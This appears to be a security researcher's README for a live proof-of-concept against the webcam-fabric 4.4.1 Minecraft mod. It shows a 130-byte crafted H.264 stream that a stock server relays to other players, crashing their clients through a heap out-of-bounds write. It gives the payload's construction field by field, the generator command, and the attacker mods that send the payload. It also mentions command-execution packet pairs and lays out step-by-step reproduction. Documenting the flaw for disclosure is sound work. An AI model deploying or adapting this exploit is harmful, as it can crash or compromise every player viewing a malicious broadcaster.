# Live PoC — webcam-fabric 4.4.1 remote decoder crash (attacker → server → victim on Minecraft 1.21.11)

Reproduces the heap out-of-bounds write ([../docs/FINDING.md](../docs/FINDING.md)) **live in-game**: a Minecraft 1.21.11 server (Linux, Docker) relays a crafted `VideoC2SPacket` from the attacker client to the victim client on Windows; the victim's JVM dies in `javah264.dll` while decoding.

![demo](../images/demo.gif)

```
Attacker client (Windows) --UDP 25454--> wc-live-server (Linux/Docker, stock WebcamServer) --UDP 25454--> Victim client (Windows)
 VideoC2SPacket(NalUnit seq=1, 130 B)      relayed unchanged as VideoS2CPacket(source, nal)         H264Decoder.decodeRGBA -> crash
```

## Confirmed runs

| Run | Payload | Result | Evidence |
|---|---|---|---|
| 2026-12-18 03:09 / 03:12 | `payloads/svcsmall.264` (128 B, 16×64, `first_mb 1023`) | victim JVM killed twice (direct native fault once, heap corruption in a GC thread the other time) | `../evidence/live/victim_hs_err_pid180324_gc_crash.log`, `victim_hs_err_pid181576_gc_crash.log` |
| 2026-12-18 03:15:14 | `payloads/var_256_4095.264` (130 B) | `EXCEPTION_ACCESS_VIOLATION` at `javah264.dll` native code, thread `Webcam Client #0` | `../evidence/live/victim_hs_err_pid97660.log`, `victim_client.out.log`, `attacker_client.out.log`, `server_latest.log` |
| 2026-12-22 01:07:57 | `payloads/var_256_4095.264` (130 B) | `EXCEPTION_ACCESS_VIOLATION` at `javah264.dll+0x92bc4` (zeroing `pNzc[4095]`), same stack | `../evidence/live/hs_err_pid185988.log`, `spy-185988.log`, `attacker_client.out.log`, `server_docker.log` |

Timeline of the 2026-12-22 run (host time UTC+3; the Docker server logs in UTC):

```
01:07:36  attacker chat: Victim joined the game
01:07:57  [wc-atk] sending seq=1 len=130 path=…/var_256_4095.264 … via /[REDACTED_IP]
01:07:57  [wc-atk] sent seq=1 len=130
01:07:57  hs_err_pid185988.log  Time: Tue Dec 22 01:07:57 2026
          EXCEPTION_ACCESS_VIOLATION (0xc0000005) at pc=0x00007ff821572bc4
          siginfo: writing address 0x0000022af4c73078
01:07:58  attacker chat: Victim left the game
```

Faulting stack (`../evidence/live/hs_err_pid185988.log`):

```
Java frames:
j  ru.dimaskama.javah264.H264Decoder.decodeRGBA0(J[B)Lru/dimaskama/javah264/DecodeResult;+0
j  ru.dimaskama.javah264.H264Decoder.decodeRGBA([B)Lru/dimaskama/javah264/DecodeResult;+17
j  ru.dimaskama.webcam.client.DisplayingVideo.acceptVideoPacket([B)V+12
j  ru.dimaskama.webcam.client.VideoPacketBuffer.receivePacket(I[B)V+73
j  ru.dimaskama.webcam.client.DisplayingVideo.onVideoPacket(JLru/dimaskama/webcam/net/VideoSource;Lru/dimaskama/webcam/net/NalUnit;)V+19
j  ru.dimaskama.webcam.client.DisplayingVideoManager.onVideoPacket(...)+70
j  ru.dimaskama.webcam.client.net.WebcamClient.channelRead0(...)+249
j  ru.dimaskama.webcam.client.net.DecryptDecodeInboundS2CHandler.channelRead0(...)+95
```

The faulting address is `pData[0] + 0x3ab53d8` (picture buffer of the 130-byte stream); the instruction `mov qword ptr [rbp], r13` at `javah264.dll+0x92bc4` belongs to the 24-byte `pNzc[iMbXy]` zeroing in `WelsDecodeMbCavlcISlice` (`ST32A4(&pNzc[0..20], 0)`), reached from `WelsDecodeSlice` with the SVC subset-SPS geometry (`16×257` macroblocks) at `first_mb_in_slice = 4095`.

## Payload construction (130 bytes)

`mkpoc_live.py` builds a tiny stream with the same trick as `poc/mkpoc25.py`:

1. `SPS` 0 — 256×64 (`16×4` MBs, `log2_max_frame_num_minus4 0`, `poc_type 2`, `max_num_ref_frames 0`, `gaps 0`, `direct_8x8 1`) taken from an ffmpeg libx264 baseline frame;
2. `PPS` 0;
3. `Subset SPS` 0 — profile 83, same frame_num/poc fields, **16×257 MB = 256×4112**, SVC extension flags;
4. `IDR` slice, pps 0, `first_mb 0`, one I-frame covering the 64-MB picture;
5. NAL type 20 (SVC ext, dependency 0, `no_inter_layer_pred_flag 1`, ext header `40 80 04`), same pps 0, `first_mb_in_slice = 4095` (MB index 4095 of the 16×257 map), I-slice, one I_NxN MB → per-MB stores run past the 64-MB arrays (4-byte `pSliceIdc` + the 24-byte `pNzc` zeroing + intra-mode bytes).

```
python mkpoc_live.py payloads/b256x64_base.264 256 4095 var_256_4095.264
```

## Why the 2,721-byte standalone PoC is not the live payload

Netty 4.2.7 `DefaultDatagramChannelConfig` initializes `FixedRecvByteBufAllocator(2048)`; the mod never raises it. `NioDatagramChannel.doReadMessages` receives into a 2048-byte buffer and **silently truncates larger UDP datagrams**. The C2S envelope is `1 (0xCC) + 16 (UUID) + 12 (IV) + 1 (packet id) + 4 (seq) + 2 (len) + data + 16 (GCM tag) = 52 + data` bytes, so a 2,721-byte H.264 payload produced a 2,773-byte datagram → truncated at the server → GCM tag mismatch → packet dropped (the server swallows the exception unless `debug_mode: true`). The S2C relay (`~88 + data`) would truncate too.

Constraint: **data ≤ 1,996 bytes** (C2S ≤ 2048) and **≤ ~1,960 bytes** (S2C ≤ 2048).

## Server-side prerequisites (defaults, verified in bytecode)

`WebcamServer.channelRead0` relays every `VideoC2SPacket` from a broadcaster (`broadcast_permission` default true) to all viewers within `max_display_distance` (100.0) in the same level (`display_self_webcam` / `view_permission` defaults true). No crafted server is needed — the stock server relay is the amplifier: one malicious broadcaster crashes every viewer in range.

## Layout

| Path | What |
|---|---|
| `payloads/var_256_4095.264` | final 130-byte crashing stream (used for the kills) |
| `payloads/svcsmall.264` | 128-byte variant (16×64, `first_mb 1023`) — killed the victim twice |
| `payloads/svc25.264` | original 2,721-byte PoC (`../poc/svc25.264`) — exceeds the 2048-byte UDP receive buffer |
| `payloads/b256x64_base.264` | 658-byte ffmpeg libx264 baseline 256×64 frame the small payloads are built from |
| `mkpoc_live.py`, `bits.py` | generator (reproduces `payloads/var_256_4095.264` byte-for-byte) |
| `mkpoc_b.py`, `gen4.py`, `gen_pair.py`, `cavlc_tables.py` | generators for I16 / I4x4 / I_PCM macroblocks and the two-packet command-execution pairs |
| `mods/AttackMod.java`, `mods/fabric.mod.json` | the simple attacker Fabric mod (`wc-exploit`): polls `<gameDir>/attack.trigger`, sends the file's payload as one `VideoC2SPacket` |
| `mods/src/wc/atk/AtkMod.java` | queue attacker mod (`wc-atk`): polls `atk.queue`, lines `<seq|auto> <path> [delay_ms]` |
| `mods/src/wc/spy/SpyMod.java` | victim-side observer mod (`wc-spy`): logs decoder pointers (`STATE/DQ/PIC/SLOT`) to `spy-<pid>.log` |
| `launch/run-client.sh`, `launch/log4j.xml` | launches a vanilla 1.21.11 Fabric client (KnotClient, no launcher) |
| `server/` | `server.properties` (offline mode, flat world), `server-webcam.json` → `config/webcam/server.json`, `common.json` |
| `../evidence/live/` | crash logs, client/server logs, spy logs, layout table |

## How to reproduce from scratch

Prereqs: JDK 21, Docker, Python 3, ffmpeg, and the Gradle/Fabric caches referenced by `launch/run-client.sh` (vanilla client jar, Mojang libs incl. Netty 4.2.7, fabric-loader, intermediary 1.21.11-v2, assets).

1. **Server (Docker, Linux):**

   ```
   server/  <->  /srv      mods/: fabric-api-0.141.7+1.21.11.jar, webcam-fabric-4.4.1-1.21.11.jar
                           config/webcam/server.json = server/server-webcam.json
                           config/webcam/common.json = server/common.json

   docker run -d --name wc-live-server -p 25565:25565 -p 25454:25454/udp \
     -v "<serverDir>:/srv" eclipse-temurin:21-jdk \
     bash -c 'cd /srv && java -Xms512M -Xmx1536M -jar fabric-server-launcher.jar nogui'
   ```

2. **Clients (Windows, two gameDirs `client-attacker` / `client-victim`):**

   each has `mods/fabric-api-0.141.7+1.21.11.jar`, `mods/webcam-fabric-4.4.1-1.21.11.jar`, `config/webcam/client.json` (`show_webcams: true, webcam_enabled: false` on the victim; `show_webcams: false` on the attacker so it does not render its own relayed frame), `blocked_sources.json {}`; the attacker additionally has the helper mod (`wc-exploit` or `wc-atk`).

   ```
   bash launch/run-client.sh Victim   [REDACTED_UUID] <victimGameDir>   854 480
   bash launch/run-client.sh Attacker [REDACTED_UUID] <attackerGameDir> 854 480
   ```

3. **Trigger** (once both are in game and logs say `Successfully authenticated to server`):

   ```
   echo "<abs path>/payloads/var_256_4095.264" > <attackerGameDir>/attack.trigger
   ```

4. The victim's `client.out.log` gets the `hs_err` path and `EXIT`; `hs_err_pid*.log` shows the native fault; the attacker's chat shows `Victim left the game`.

## Note on the earlier dead end

The first live trigger with the original 2,721-byte `svc25.264` produced a 2,773-byte C2S datagram; it was silently truncated to 2048 by the server's Netty receive buffer, GCM authentication failed and nothing was relayed (victim survived). A hardening note for the mod: set a larger `RecvByteBufAllocator` or enforce the datagram size.
